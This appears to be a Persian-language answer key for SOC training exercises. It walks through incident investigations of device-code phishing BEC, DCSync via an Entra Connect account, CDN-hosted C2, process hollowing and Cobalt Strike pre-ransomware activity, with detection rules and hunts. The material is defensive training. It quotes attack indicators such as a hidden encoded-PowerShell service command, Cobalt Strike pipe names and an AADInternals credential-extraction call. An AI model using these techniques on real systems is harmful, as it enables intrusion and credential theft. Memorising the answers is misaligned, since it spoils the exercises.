4. فرم را در سمت سرور درست کن : فهرست مجاز پسوند، بررسی محتوا، نام تصادفی برای فایل ذخیره‌شده، و نگه‌داری خارج از ریشه‌ی وب.
5. رمز `site_rw` را عوض کن. ببین آیا همین رمز جای دیگری هم استفاده شده است.
6. ‏log_format ‏B-WEB1 را با `$http_x_forwarded_for` یا ماژول real_ip با اعتماد فقط به 10.20.30.5 درست کن.
7. ‏auditd را با rule‌های L2-04 روی B-WEB1 نصب کن.

**detection**

‏rule ‏102410 از L2-04 گرفت. خوب بود.
زودتر : ‏rule ‏102412 از L2-04 (درخواست به اسکریپت در پوشه‌ی upload) روی access log ‏B-PROXY1، که آدرس واقعی را هم دارد.
‏Sigma : ‏POST به فرم upload و GET به فایل `.php` در `/uploads/` از یک IP در 10 دقیقه.

**درس**

موقعیت : ‏access log سرور پشت reverse proxy.
‏junior : آدرسی را که در log می‌بیند مهاجم فرض می‌کند و همان را مسدود می‌کند.
‏senior : قبل از هر block، مسیر ترافیک را رسم می‌کند. می‌داند پشت proxy، ‏remote_addr همیشه proxy است.
درس : قبل از مسدود کردن یک IP بپرس آن IP در توپولوژی چه نقشی دارد. مسدود کردن proxy یعنی DoS به دست خودت.

---

### پاسخ T-2116

**قدم‌های بررسی**

1. سه نقطه‌ی کور بررسی junior :
   - فقط `New-InboxRule` و `Set-InboxRule` را جست. ‏rule ساخته‌شده از EWS یا Outlook desktop با `UpdateInboxRules` ثبت می‌شود (L2-08).
   - ‏`Get-InboxRule` فقط وضعیت **امروز** را نشان می‌دهد. ‏rule حذف‌شده دیده نمی‌شود.
   - فقط sign-in های interactive را دید. استفاده‌ی مهاجم از token در non-interactive ثبت می‌شود.
2. ‏message trace را بخوان : هر سه یادآوری فروشنده‌ی واقعی Delivered شده‌اند. پس ایمیل به صندوق رسیده و بعد جابه‌جا شده است.
3. ‏UAL کامل را بخوان : ‏`UpdateInboxRules` در 03-03 ساعت 05:14:22 با نام «.»، شرط فرستنده‌ی nordfreight.example و انتقال به Conversation History با علامت خوانده‌شده. حذف همان rule در 03-12، دو روز بعد از پرداخت. بعد SoftDelete سه آیتم.
4. ‏sign-in را بخوان : ‏05:09:12 ورود interactive کاربر از دفتر با `authenticationProtocol` برابر deviceCode. بیست‌وهشت ثانیه بعد، token از 203.0.113.191 با `python-requests` استفاده می‌شود.
5. ایمیل 03-03 را بخوان : ‏device code phishing. کاربر خودش کد را وارد کرده و MFA را هم خودش زده است. برای همین «MFA satisfied» گمراه‌کننده است.
6. ایمیل 03-05 را بخوان : از دامنه‌ی `nord-freight.example` با خط تیره، ثبت‌شده در 03-02.

**timeline (UTC)**

| زمان | رخداد | evidence |
|---|---|---|
| 03-02 | ثبت دامنه‌ی nord-freight.example | E3 |
| 03-03 05:06:12 | ایمیل device code phishing | ‏E1، E2 |
| 03-03 05:09:12 | کاربر کد را وارد می‌کند، MFA از دفتر | E4 |
| 03-03 05:09:40 | استفاده‌ی token از 203.0.113.191 | E4 |
| 03-03 05:14:22 | ‏rule مخفی‌کننده | E5 |
| 03-03 05:20:03 | خواندن 214 آیتم | E5 |
| 03-04 08:03:10 | یادآوری واقعی، پنهان شد | ‏E1، E5 |
| 03-05 07:41:10 | ایمیل جعلی «حساب جدید» | ‏E1، E3 |
| 03-08 و 03-11 | دو یادآوری واقعی دیگر، پنهان شدند | E1 |
| 03-10 | پرداخت 61,250 یورو | E6 |
| 03-12 08:02:17 | حذف rule | E5 |
| 03-12 08:03:40 | حذف سه آیتم از Conversation History | E5 |

**چرا SPF، DKIM و DMARC قبول شدند**

این سه فقط می‌گویند ایمیل واقعاً از دامنه‌ی اعلام‌شده آمده است.
مهاجم دامنه‌ی خودش را ثبت کرده و برایش رکوردهای درست ساخته است. پس هر سه pass می‌شوند.
احراز هویت ایمیل جعل دامنه را می‌گیرد، نه دامنه‌ی شبیه.

**verdict**

‏true positive : ‏BEC با دسترسی به صندوق r.mousavi.
‏severity ‏P1 : زیان مالی 61,250 یورو و دسترسی ادامه‌دار به صندوق واحد پرداخت.
اطمینان : بالا.

**attack chain**

‏T1583.001 : ثبت دامنه‌ی شبیه.
‏T1566.002 : ایمیل phishing با دستور device code.
‏T1528 : گرفتن token برنامه با device code flow.
‏T1550.001 : استفاده از token از زیرساخت مهاجم.
‏T1114.002 : خواندن ایمیل از راه دور.
‏T1564.008 : ‏rule مخفی‌کننده‌ی ایمیل.
‏T1656 : جعل هویت فروشنده.
‏T1070.008 : پاک کردن ایمیل و rule.

**اولویت ساعت اول**

1. مالی : همین حالا مدیر مالی با بانک تماس بگیرد و درخواست برگشت یا توقیف وجه را ثبت کند. ساعت‌های اول در موفقیت این درخواست مهم‌اند. این اولین containment است.
2. هویت : ‏session ها و refresh token های r.mousavi را باطل کن (revoke)، رمز را عوض کن، روش‌های MFA را بازبینی کن. فقط عوض کردن رمز، refresh token موجود را لزوماً باطل نمی‌کند.
3. ‏203.0.113.191 را در named location مسدود کن، مثل INC-2027-007 در L2-08.
4. ‏scope : ‏UAL و sign-in همه‌ی کاربران را برای 203.0.113.191، برای `python-requests` و برای deviceCode در 30 روز بگرد. ایمیل 03-03 به چه کسان دیگری رسید؟
5. فروشنده را از کانال مستقل (تلفن ثبت‌شده) خبر کن.
6. ایمیل‌های پنهان‌شده را با eDiscovery برگردان و به پرونده اضافه کن.

‏**detection و hardening**

‏rule ‏102045 : فرزند 102816 از L2-08، ‏`UpdateInboxRules` با انتقال به پوشه‌ی کم‌دیده یا MarkAsRead.
‏rule ‏102046 : ‏`RemoveMailboxRule` روی همان صندوق در 14 روز بعد از ساخت.
‏Sigma : ‏sign-in با deviceCode برای کاربرانی که دلیل کاری ندارند.
‏hardening : ‏Conditional Access برای مسدود کردن device code flow (به‌جز استثناهای لازم). فرایند تأیید تغییر حساب بانکی با تماس تلفنی به شماره‌ی ثبت‌شده.

**درس**

موقعیت : کاربر می‌گوید rule ندارد و همه‌ی sign-in ها «MFA satisfied» هستند.
‏junior : وضعیت فعلی را می‌بیند و نتیجه می‌گیرد «هیچ‌وقت نبوده».
‏senior : تاریخچه را می‌خواند، نه وضعیت را. ‏UAL همه‌ی operation ها را می‌خواند، و non-interactive را هم.
درس : ‏Get-InboxRule یک عکس از امروز است. سؤال حادثه درباره‌ی گذشته است و جوابش در audit log است.

---

### پاسخ T-2117

**قدم‌های بررسی**

1. ‏4662 را به 4624 وصل کن : ‏`SubjectLogonId` ‏0x4d2a11 در 4662 همان `TargetLogonId` در 4624 است. آن 4624 از 10.10.10.30 آمده، نه از SYNC01.
2. ‏baseline را بخوان : در هفت روز، این حساب 5,040 بار از 10.10.10.12 با Kerberos آمده است. حالا یک بار از SRV-LNX01 با NTLM و بدون نام workstation. حساب همان است. منبع و پروتکل عوض شده‌اند.
3. ‏Zeek ‏dce_rpc تأیید می‌کند : ‏DRSBind، سه DRSGetNCChanges و DRSUnbind از 10.10.10.30. این DCSync است.
4. حساب MSOL_ از کجا آمد؟ ‏SYNC01 را ببین : ‏it.admin در 01:21:40 با RDP از 10.10.10.30 وارد شد، AADInternals را load کرد و `Get-AADIntSyncCredentials` را اجرا کرد. این تابع credential حساب connector را از پیکربندی Entra Connect بیرون می‌کشد.
5. ‏it.admin چرا روی SYNC01 ‏admin بود؟ «موقت» از 2027-02-20.
6. رمز it.admin از کجا آمد؟ اسکریپت `gpo-report.sh` روی SRV-LNX01 آن را به‌صورت متن ساده دارد.
7. مهاجم چطور به SRV-LNX01 رسید؟ ‏SSH با رمز analyst از 10.10.99.5. همان رمزی که L2-04 «سوخته» اعلام کرد. rollback به `pre_L204_20270201` رمز قدیمی را برگرداند و کسی آن را عوض نکرد.

**verdict**

‏true positive : ‏DCSync با حساب قانونی Entra Connect از host غیرمجاز.
پیشنهاد Tier 1 رد می‌شود.
‏severity ‏P1 : ‏hash های دامنه، احتمالاً شامل krbtgt، خوانده شده‌اند.
اطمینان : بالا.

**attack chain**

| زمان | مرحله | ATT&CK |
|---|---|---|
| 01:05:40 | ‏SSH به SRV-LNX01 با رمز سوخته‌ی analyst | ‏T1021.004، T1078.003 |
| قبل از 01:21 | خواندن رمز it.admin از اسکریپت | T1552.001 |
| 01:21:40 | ‏RDP به SYNC01 با it.admin | ‏T1021.001، T1078.002 |
| 01:26:31 تا 01:27:02 | استخراج credential حساب connector با AADInternals | ‏T1555 (نزدیک‌ترین technique، بخش جزئیات نامطمئن) |
| 01:47:11 | ‏NTLM logon به DC01 با MSOL_ از SRV-LNX01 | T1078.002 |
| 01:47:12 تا 01:47:14 | ‏DCSync | T1003.006 |

‏**scope : چه چیزی سوخته است**

همه‌ی hash های دامنه، چون نمی‌دانی DRSGetNCChanges دقیقاً کدام اشیا را برگرداند. سه فراخوانی در 1.7 ثانیه می‌تواند چند حساب هدف یا کل دامنه باشد.
‏krbtgt : پس golden ticket ممکن است.
رمز MSOL_7c1e4a92b05d.
رمز it.admin و analyst.
هر credential دیگری که روی SYNC01 ذخیره شده است.
سمت cloud : مهاجم با کنترل SYNC01 روی هویت hybrid هم اثر دارد. sign-in و audit log در Entra را برای همین بازه بخوان.

‏**containment و eradication**

1. ‏SRV-LNX01 و SYNC01 را از شبکه جدا کن (حافظه اول، روش L2-03 و L2-04).
2. ‏it.admin و analyst را غیرفعال کن.
3. رمز حساب connector را عوض کن، با روش مستند Microsoft برای Entra Connect، تا sync نشکند. این کار را با مالک هویت هماهنگ کن.
4. ‏krbtgt را دو بار reset کن، با فاصله‌ای که L2-06 گفت، بعد رمز همه‌ی حساب‌های Tier 0 و سرویس.
5. ‏it.admin را از administrators محلی SYNC01 بیرون بیاور.
6. ‏SYNC01 را Tier 0 اعلام کن : همان کنترل‌های DC. فقط حساب‌های Tier 0 روی آن logon کنند.
7. اسکریپت‌های دارای رمز را پاک کن و رمز را به vault ببر.
8. یک قاعده در runbook ‏rollback : بعد از هر rollback، credential هایی که بعد از snapshot سوخته اعلام شده‌اند دوباره عوض شوند.

**بازنویسی استثنای ^MSOL_**

استثنا باید روی **ترکیب حساب و منبع** باشد، نه فقط نام.
در Wazuh، ‏4662 آدرس منبع ندارد. پس استثنا را روی 4624 بگذار : ‏rule ‏102020 هر 4624 حساب `^MSOL_` از IP خارج از فهرست `l211-sync-servers` را با level 14 نشان می‌دهد.
‏rule ‏102021 هر logon حساب MSOL_ با NTLM را نشان می‌دهد، چون baseline فقط Kerberos است.
‏suppression ‏Suricata را فقط با `track by_src` و IP مشخص نگه دار. همان کاری که برای SYNC01 شد درست بود. اضافه کردن 10.10.10.30 غلط بود.

**درس**

موقعیت : حسابی که «همیشه» replication انجام می‌دهد و در rule استثنا شده است.
‏junior : نام حساب را می‌بیند و استثنا را گسترش می‌دهد.
‏senior : می‌پرسد «از کجا؟» و «با چه پروتکلی؟». حساب قانونی از host غیرقانونی، حمله است.
درس : استثنای بر اساس نام حساب، دعوت‌نامه برای مهاجمی است که همان حساب را بدزدد. استثنا را به منبع گره بزن.

---

### پاسخ T-2118

**قدم‌های بررسی**

1. ‏IP یک CDN هزاران دامنه را سرویس می‌دهد. reputation آن IP درباره‌ی هیچ‌کدام از آن دامنه‌ها چیزی نمی‌گوید. محور بررسی باید نام (SNI و DNS) باشد، نه IP.
2. نام را بسنج : دامنه 15 روز قبل از اولین تماس ثبت شده و گواهی‌اش یک روز بعد صادر شده است. فقط یک host در کل شبکه به آن وصل می‌شود. JA4 آن host با JA4 مرورگرش فرق دارد.
3. رفتار را بسنج : هر 61 ثانیه با jitter حدود 10 درصد، ‏1,413 اتصال در یک روز، بایت کم و ثابت. این beacon است.
4. ‏process را روی host پیدا کن : ‏Sysmon 22 و Sysmon 3 هر دو به `msedgeupdate.exe` در AppData اشاره می‌کنند. updater واقعی Edge در Program Files (x86) است و امضا دارد. این یکی امضا ندارد.
5. منشأ را پیدا کن : نصب‌کننده‌ی «CAD Viewer» دانلودشده در 03-17، فایل را نوشت و scheduled task ساخت.
6. مقایسه‌ی ردیف دوم RITA : ‏www.partner-portal.example روی همان IP است، 9 کلاینت دارد، از 2015 ثبت شده و الگوی دوره‌ای ندارد. این همان چیزی است که با block کردن IP قطع می‌شد.

**چرا block کردن IP غلط است**

‏192.0.2.150 و 151 بین هزاران سایت مشترک‌اند.
مسدود کردنشان پورتال خرید شریک تجاری و سایت‌های دیگر را برای همه قطع می‌کند.
مهاجم هم فقط با تغییر رکورد DNS یا رفتن به edge دیگر CDN، با همان نام برمی‌گردد.

**verdict**

‏true positive : ‏C2 روی HTTPS با دامنه‌ی مهاجم پشت CDN.
‏severity ‏P2 : یک host. اگر hunt host دیگری پیدا کرد، بالا ببر.
اطمینان : بالا برای beacon و process. متوسط برای «فقط یک host» تا وقتی hunt روی ایستگاه‌های بدون Sysmon هم با Zeek تمام شود.

**attack chain**

‏T1204.002 : اجرای نصب‌کننده‌ی جعلی.
‏T1036.005 : نام و مسیر شبیه updater ‏Edge.
‏T1053.005 : ‏scheduled task با trigger logon.
‏T1071.001 : ‏C2 روی HTTPS.
‏T1665 : پنهان کردن زیرساخت پشت CDN.

**آیا domain fronting است؟**

نه.
در domain fronting، ‏SNI یک دامنه‌ی معتبر است و هدر Host داخل TLS دامنه‌ی مهاجم.
این‌جا SNI خود دامنه‌ی مهاجم است. مهاجم فقط دامنه‌ی خودش را پشت CDN گذاشته است.
بیشتر CDN های بزرگ domain fronting را از سال‌های 2018 تا 2024 مسدود کرده‌اند (بخش منابع). بدون TLS inspection هم نمی‌توانی Host داخلی را ببینی.

‏**containment در محیط بدون TLS inspection**

1. ‏B-WS034 را ایزوله کن و حافظه بگیر. حساب n.hosseini را reset کن.
2. دامنه را روی DNS داخلی (B-DC1 و B-DC2) sinkhole کن. همه‌ی ایستگاه‌ها از همین DNS استفاده می‌کنند.
3. روی B-FW-EDGE، URL filtering یا custom URL category برای نام دامنه بساز. فایروال SNI را بدون decrypt هم می‌بیند. جزئیات این قابلیت را در مستند PAN-OS نسخه‌ی خودت چک کن.
4. ‏hunt : نام دامنه، JA4، hash فایل و نام task روی همه‌ی ایستگاه‌ها. برای ایستگاه‌های بدون Sysmon از Zeek و DNS استفاده کن.
5. ‏abuse را به CDN گزارش بده تا دامنه از سرویسش حذف شود.
6. دامنه‌ی نصب‌کننده (`cadviewer-free.example`) را هم مسدود کن و ببین چه کسان دیگری از آن دانلود کرده‌اند.

**detection**

‏rule ‏102025 : Sysmon 1 برای فایل به نام updater ‏Edge یا Google خارج از Program Files.
‏hunt هفتگی : دامنه‌ای با سن زیر 30 روز، فقط یک یا دو کلاینت، و beacon score بالای 0.8 در RITA.
‏Sigma : ‏Sysmon 22 از processی در AppData برای دامنه‌ای غیر از دامنه‌های شناخته‌شده‌ی Microsoft. با فهرست مجاز تنظیم کن.

**درس**

موقعیت : مقصد beacon یک IP پرطرفدار CDN است.
‏junior : یا IP را تمیز می‌بیند و می‌بندد، یا IP را مسدود می‌کند و نیمی از وب را قطع می‌کند.
‏senior : روی چیزی pivot می‌کند که مهاجم کنترلش را دارد : نام دامنه، سن آن، شیوعش در شبکه، fingerprint کلاینت و process.
درس : پشت CDN، IP یک شاخص مشترک است. نام و رفتار شاخص اختصاصی‌اند.

---

### پاسخ T-2119

**قدم‌های بررسی**

1. امضا و hash فایل روی دیسک فقط درباره‌ی فایل روی دیسک حرف می‌زنند. سؤال درباره‌ی کدی است که الان در حافظه اجرا می‌شود.
2. نشانه‌های بدون حافظه : ‏dllhost بدون `/Processid:{...}` و با والدی که از Downloads آمده و دو ثانیه بعد بسته شده است. ‏dllhost عادی را svchost ‏DcomLaunch می‌سازد (E2).
3. حافظه را بخوان :
   - ‏pstree : والد 9120 دیگر نیست. ‏psscan آن را به‌عنوان process بسته‌شده پیدا می‌کند.
   - ‏hollowprocesses : آدرس image در PEB با فایل dllhost.exe پشتیبانی نمی‌شود، و حفاظت region اجرایی RWX است.
   - ‏malfind : ‏region خصوصی (VadS) با PAGE_EXECUTE_READWRITE و سرآیند MZ درست روی آدرس image.
   - ‏vadinfo : هیچ VAD ای از فایل dllhost.exe نگاشت نشده است. image اصلی unmap شده است.
   - ‏dlllist : ‏PEB هنوز می‌گوید dllhost.exe، ولی DLL ها با یک dllhost عادی نمی‌خوانند : WinHTTP و Crypt32 هست و combase و ole32 نیست.
   - ‏netscan : اتصال به 10.10.99.5:8443 مال همین PID است.
4. ‏region دامپ‌شده یک PE دیگر است : 249,856 بایت در برابر 21,504 بایت فایل روی دیسک، با timestamp ‏2027-03-15 و importهای شبکه.
5. ‏pdfreader_setup.exe را از Downloads جمع کن (اگر هنوز هست) و با روش L2-07 روی MAL-NET triage کن.

**verdict**

‏true positive : ‏process hollowing ‏(T1055.012) در dllhost.exe با C2 روی HTTPS.
‏severity ‏P2.
اطمینان : بالا. سه نشانه‌ی مستقل در حافظه (PEB و VAD، حفاظت RWX با MZ، DLL های ناهم‌خوان) و یک نشانه در Sysmon 1 (والد و command line).

**attack chain**

‏T1204.002 : کاربر نصب‌کننده‌ی جعلی را اجرا کرد.
‏T1055.012 : ‏process hollowing در dllhost.exe.
‏T1036 : پنهان شدن پشت یک binary امضاشده‌ی ویندوز.
‏T1071.001 : ‏C2 روی پورت 8443.

**چرا ابزارها چیزی ندیدند**

‏Sysmon 8 : ‏hollowing کلاسیک process را suspended می‌سازد، image را unmap می‌کند، کد را می‌نویسد، context ‏thread اصلی را عوض می‌کند و thread را ادامه می‌دهد. هیچ thread از راه دور ساخته نمی‌شود. پس CreateRemoteThread رخ نمی‌دهد.
‏Defender : اسکن فایل روی دیسک را بررسی کرد. فایل روی دیسک سالم است. کد مخرب فقط در حافظه است و نصب‌کننده هم دیگر اجرا نمی‌شود.
‏Sysmon 25 : برای تشخیص جایگزینی image طراحی شده است. همه‌ی گونه‌های hollowing را نمی‌گیرد. این‌که چرا در این گونه صدا نداد را با اطمینان نمی‌دانم. جزو جزئیات نامطمئن است و باید در lab با Atomic ‏T1055.012 تست شود.
‏rule ‏102310 از L2-03 فقط برای فهرست ابزارهای غیرشبکه‌ای مثل notepad نوشته شده بود. dllhost در آن فهرست نیست.

**ارزیابی پیشنهاد reboot**

بدترین تصمیم ممکن بود.
کد فقط در حافظه است و persistence روی دیسک پیدا نشد. reboot تنها evidence را پاک می‌کرد و نمونه‌ی PE را از دست می‌دادی.
اگر persistence ای هست که ندیده‌ای، بعد از reboot برمی‌گردد و تو حتی نمی‌دانی دنبال چه بگردی.
ترتیب درست از L2-01 و L2-03 : حافظه، بعد ایزوله، بعد تصمیم.

‏**containment و detection**

1. ‏WS01 را با MikroTik از 10.10.99.0/24 جدا کن. حافظه را قبلاً گرفته‌ای.
2. ‏hash نمونه‌ی حافظه و نصب‌کننده را hunt کن. دنبال dllhost بدون `/Processid` روی همه‌ی hostها بگرد.
3. حساب m.ahmadi را reset کن.
4. ‏WS01 را از نو بساز، چون نمی‌دانی payload در حافظه چه کرده است.

‏rule ‏102030 : Sysmon 1 برای dllhost.exe بدون `/Processid`.
‏rule ‏102031 : ‏dllhost.exe با والدی غیر از svchost.exe.
‏hunt دوره‌ای در حافظه : در L3 با Velociraptor انجام می‌شود (L3-04).

**درس**

موقعیت : ‏binary امضاشده با hash سالم که beacon می‌زند.
‏junior : امضای فایل روی دیسک را دلیل سلامت process می‌گیرد و reboot پیشنهاد می‌کند.
‏senior : می‌داند امضا متعلق به فایل است، نه به process در حال اجرا. اول حافظه را می‌گیرد.
درس : فایل سالم به معنی process سالم نیست. وقتی شبکه و دیسک با هم نمی‌خوانند، جواب در حافظه است.

---

### پاسخ T-2120

**قدم‌های بررسی**

1. ‏inventory ‏evidence باقی‌مانده را بنویس، قبل از این‌که چیز دیگری از دست برود :

| منبع | وضعیت | چه می‌گوید |
|---|---|---|
| دیسک و حافظه‌ی WS02 | از بین رفته | – |
| ‏alert های Wazuh از agent 004 | فقط alert، archives خاموش | فقط 102340 |
| ‏Zeek روی so01 | موجود | دانلود، POST و الگوی polling |
| ‏PCAP روی so01 | موجود تا 2027-03-21 | خود فایل zip و محتوای POST |
| ‏IPFIX روی ANL01 | موجود | حجم دو جهت |
| ‏EX01 | ایمیل هنوز در صندوق | لینک و فرستنده |
| ‏DC01 | موجود | استفاده از رمز در 03-26 |
| ‏snapshot ‏Proxmox | فقط قبل از حادثه | به درد این پرونده نمی‌خورد |
| ‏ticket helpdesk | موجود | روایت کاربر و تصمیم‌ها |

2. نمونه را برگردان : ‏PCAP روی so01 هنوز روز 03-24 را دارد. فایل zip را از PCAP با روش carving فصل L2-05 بیرون بکش و sha256 را با `files.log` مقایسه کن. ‏PCAP تا چند روز دیگر می‌چرخد. همین امروز این کار را بکن.
3. ‏POST را از PCAP بخوان : ‏1,284,551 بایت. اگر رمزنگاری نشده باشد، می‌بینی چه داده‌ای رفت. اگر شده باشد، فقط حجم را داری.
4. نمونه را روی MAL-NET با روش L2-07 triage کن تا قابلیت‌هایش را بفهمی : پنجره‌ی جعلی رمز، جمع‌آوری اطلاعات مرورگر، و غیره.
5. ‏timeline را با سطح اطمینان بنویس.

‏**timeline و اطمینان**

| زمان (UTC) | ادعا | evidence | اطمینان |
|---|---|---|---|
| 03-24 07:10:02 | ایمیل با لینک به s.rahimi رسید | EX01 | تأییدشده |
| 07:12:30 | ‏zip دانلود شد | Zeek ‏http و files | تأییدشده |
| 07:18:31 | ‏TeamsUpdateFix.exe از داخل zip اجرا شد | ‏alert ‏102340 | تأییدشده |
| حدود 07:18 | پنجره‌ی جعلی رمز و وارد کردن رمز | ‏ticket ‏helpdesk، گفته‌ی کاربر | محتمل |
| 07:19:05 | ‏1.28 MB به مهاجم رفت | ‏Zeek، IPFIX | تأییدشده برای حجم؛ نامعلوم برای محتوا |
| 07:19:35 تا 08:09:50 | ‏polling برای دستور | Zeek | تأییدشده |
| 08:10:14 | ‏agent قطع شد، ‏reimage | ‏alert، ticket | تأییدشده |
| 03-26 08:14:03 | ورود با رمز s.rahimi از 10.10.99.5 | DC01 | تأییدشده |

**چرا حمله‌ی 03-26 ممکن شد**

رمز کاربر در 03-24 دزدیده شد و هیچ‌کس آن را عوض نکرد.
‏reimage ماشین را پاک می‌کند. credential و token را باطل نمی‌کند.
‏helpdesk فرض کرد «ماشین تمیز است، پس مشکل حل شد».

**جواب «داده‌ای برده‌اند؟»**

‏«بله، حدود 1.28 مگابایت از ماشین s.rahimi به سرور مهاجم رفته است. این را از ترافیک شبکه با اطمینان می‌دانیم.»
‏«محتوای آن را [اگر PCAP رمزنگاری نشده : می‌دانیم و این است] / [اگر رمزنگاری شده : نمی‌دانیم]. بر اساس قابلیت‌های نمونه، محتمل است شامل رمز کاربر و اطلاعات مرورگر باشد.»
‏«بعد از 08:10 هیچ داده‌ای از این ماشین نرفته است. هر چه قبل از آن روی ماشین اتفاق افتاده را به‌خاطر reimage نمی‌توانیم کامل بازسازی کنیم.»
این شکل جواب با واژه‌های اطمینان L2-10 است : تأییدشده، محتمل، ممکن، نامعلوم.

**verdict**

‏true positive.
‏severity ‏P2 : یک حساب، استفاده‌ی واقعی علیه DC، بدون نشانه‌ی امتیاز بالاتر تا این لحظه.
اطمینان : بالا برای زنجیره، پایین برای محتوای سرقت‌شده.

**attack chain**

‏T1566.002 : ایمیل با لینک.
‏T1204.002 : اجرای فایل.
‏T1056.002 : پنجره‌ی جعلی برای گرفتن رمز.
‏T1041 : خروج داده روی کانال C2.
‏T1078.002 : استفاده از رمز دزدیده‌شده.
‏T1087.002 : جست‌وجوی LDAP در 03-26.

‏**containment و remediation**

1. حساب غیرفعال است. رمز را عوض کن، session ها را ببند، و هر token یا سرویسی که با این رمز کار می‌کند را بازبینی کن.
2. ‏10.10.99.5 را روی MikroTik مسدود کن (در lab همیشه مهاجم است، ولی قاعده را تمرین کن).
3. ایمیل 07:10:02 را از همه‌ی صندوق‌ها پیدا و حذف کن. چه کسی دیگری لینک را باز کرد؟ ‏Zeek را برای `Teams_Update_Fix.zip` و `api.winupd-telemetry.test` روی همه‌ی hostها بگرد.
4. ‏LDAP های 03-26 را بخوان تا بفهمی مهاجم دنبال چه بود.

**تغییر فرایند**

‏helpdesk : قاعده‌ی «بدون تأیید SOC، ‏reimage ممنوع» برای هر مورد مشکوک به بدافزار. ‏runbook ‏helpdesk یک قدم «تماس با SOC و صبر 30 دقیقه» داشته باشد.
‏helpdesk : هر بار کاربر رمزش را در جای مشکوک وارد کرد، reset رمز فوری است، مستقل از reimage.
‏SOC : ‏collection حداقلی قبل از reimage آماده باشد : ‏snapshot با RAM روی Proxmox (L2-01) یا triage با `L2-02-Collect-WinTriage.ps1`، حدود 20 دقیقه.
‏SOC : ‏Wazuh archives را برای گروه windows روشن کن یا حداقل Sysmon 3 و 22 را در rule های level 3 بگیر، تا event هایی که alert نمی‌سازند هم بمانند. هزینه‌ی دیسک را با retention ‏L1-02 حساب کن.
‏SOC : ‏retention ‏PCAP را بدان و در runbook بنویس. پنجره‌ی بازیابی نمونه همان retention است.

**درس**

موقعیت : ‏helpdesk با نیت خوب ماشین را سریع پاک کرد.
‏junior (در SOC) : می‌گوید «evidence نداریم» و پرونده را با «root cause نامعلوم» می‌بندد.
‏senior : فهرست evidence خارج از endpoint را می‌سازد : شبکه، PCAP، ایمیل، DC، hypervisor. نمونه را از PCAP بیرون می‌کشد و هر ادعا را با سطح اطمینانش می‌نویسد.
درس : ‏reimage ماشین را تمیز می‌کند، نه هویت را. و endpoint تنها جای evidence نیست.

---

### پاسخ T-2121

**قدم‌های بررسی**

1. ‏alert را تنها نخوان. از 5001 یک ساعت عقب برو و process والد را پیدا کن : ‏powershell ‏4108، که خودش از یک سرویس 7045 آمده است.
2. الگوی 7045 را بشناس : سرویس با نام تصادفی 7 کاراکتری، اجرا با LocalSystem، و ImagePath با `%COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand`. ابتدای base64 به `$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String(` باز می‌شود. این الگوی پیش‌فرض روش اجرای سرویس با PowerShell در Cobalt Strike است و در گزارش‌های عمومی DFIR بارها آمده است.
3. ‏pipe ها را بخوان : ‏`\postex_` با چهار کاراکتر hex، الگوی پیش‌فرض pipe های post-exploitation در Cobalt Strike نسخه‌ی 4.2 به بعد. ‏rundll32 بدون آرگومان به‌عنوان process قربانی برای job، رفتار پیش‌فرض spawnto است.
4. ‏discovery را بخوان : ‏AdFind، ‏nltest و net group. این ترکیب در گزارش‌های عمومی ransomware بارها دیده شده است.
5. ‏B-BKP1 را ببین : تلاش برای 22 و 445 روی سرور backup. اپراتورهای ransomware قبل از رمزنگاری backup را هدف می‌گیرند.
6. ‏lateral movement : ‏B-ERP1 با همان الگو از B-FS1.
7. حساب را ببین : ‏svc-pan-ldap، حساب bind ‏LDAP فایروال، عضو B-ServerAdmins و admin محلی همه‌ی سرورها. رمزش از 2022 عوض نشده است.
8. ورود را ببین : ‏GlobalProtect با حساب محلی vpn.partner از IP ای که کنار الگوی کاری پیمانکار نمی‌خواند، هر هفته جمعه یا پنجشنبه شب.

**verdict**

‏true positive : فعالیت hands-on-keyboard قبل از ransomware، با چارچوب C2 تجاری.
‏severity ‏P1 : چند سرور، حساب با امتیاز admin روی همه‌ی سرورها، هدف‌گیری backup، و Defender غیرفعال. فاز بعدی این الگو معمولاً رمزنگاری است.
‏P3 غلط است چون 5001 فقط نشانه است. والدش یک C2 فعال با LocalSystem روی سرور فایل است.
نام ابزار : ‏Cobalt Strike با اطمینان متوسط تا بالا. سه شاخص پیش‌فرض با هم می‌خوانند (ImagePath، pipe، spawnto). این شاخص‌ها قابل تغییرند و ابزارهای دیگر هم می‌توانند تقلیدشان کنند. برای اطمینان بالا، beacon را از حافظه‌ی powershell ‏4108 استخراج و config آن را parse کن (L3).

**attack chain**

| مرحله | ATT&CK |
|---|---|
| ورود با VPN و حساب محلی فایروال | ‏T1133، T1078.003 |
| ‏logon با svc-pan-ldap | T1078.002 |
| جست‌وجوی LDAP و AdFind | ‏T1087.002، T1018 |
| ‏nltest | T1482 |
| ‏net group | T1069.002 |
| ‏SMB و سرویس | ‏T1021.002، T1543.003، T1569.002 |
| ‏PowerShell | T1059.001 |
| ‏C2 روی HTTPS | T1071.001 |
| دریافت AdFind | T1105 |
| اسکن backup | T1046 |
| غیرفعال کردن Defender و exclusion | ‏T1685 (در v20.1 جای T1562.001 قبلی؛ زیرتکنیک را چک کن) |

‏**containment در 60 دقیقه‌ی اول**

‏incident lead ‏(b.tehrani) تصمیم را می‌گیرد. مدیر IT مشتری و مسئول مشتری تأیید می‌کنند. چون آخر هفته است، شماره‌ی تماس اضطراری قرارداد را بزن. منتظر شنبه نمان.

1. هویت : ‏vpn.partner و svc-pan-ldap را غیرفعال کن. session های GlobalProtect را قطع کن. (vpn.partner محلی فایروال است، روی فایروال غیرفعالش کن.)
2. شبکه : ‏203.0.113.166 را روی B-FW-EDGE مسدود کن. ‏B-FS1 و B-ERP1 را در سطح شبکه ایزوله کن تا حافظه بماند.
3. ‏backup : ‏B-BKP1 را از شبکه‌ی سرورها جدا کن و وضعیت آخرین backup سالم و نسخه‌ی offline را تأیید کن. این مهم‌ترین دارایی برای بازیابی است.
4. حافظه‌ی B-FS1 و B-ERP1 را بگیر.
5. ‏DC ها را چک کن : 4662 replication، ‏7045 روی DC، 4728 و 4732 در گروه‌های ممتاز، دسترسی به ntds.dit. اگر نشانه‌ای از Domain Admin هست، برنامه‌ی reset ‏krbtgt را آماده کن.
6. ‏Defender را دوباره روشن کن و exclusion را حذف کن، ولی بعد از جمع‌آوری evidence.

‏**hunt سراسری**

‏7045 با `%COMSPEC%` و `-encodedcommand` روی همه‌ی سرورها.
‏Sysmon 17 و 18 با `postex_`، `MSSE-`، `msagent_` و الگوهای پیش‌فرض دیگر.
‏rundll32 بدون آرگومان.
